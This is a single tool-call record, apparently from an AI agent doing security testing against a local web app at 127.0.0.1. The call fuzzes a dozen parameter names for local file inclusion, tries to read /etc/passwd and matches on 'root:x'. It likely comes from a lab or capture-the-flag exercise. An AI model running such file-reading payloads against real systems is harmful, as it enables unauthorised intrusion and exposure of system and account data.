# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":6,"fuzztag":true,"keyword":"root:x","max-requests":12,"url":"http://127.0.0.1:32863/index.php?{{list::row(file|page|view|src|img|load|path|show|action|go|include|download)}}=/etc/passwd"},"identifier":"fuzz_lfi_params"}
```

